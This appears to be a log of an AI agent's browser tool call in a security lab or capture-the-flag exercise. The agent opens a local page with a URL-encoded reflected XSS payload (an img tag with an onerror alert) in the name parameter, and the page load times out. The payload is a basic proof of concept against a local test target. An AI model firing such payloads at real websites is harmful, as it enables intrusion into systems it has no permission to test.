# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-4
- **Identifier**: open_img_onerror_payload
- **Call ID**: 3JCvFMHjLRLBTcrByXsK2cWWzbn

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 30
url: http://127.0.0.1:32847/page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32847/page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
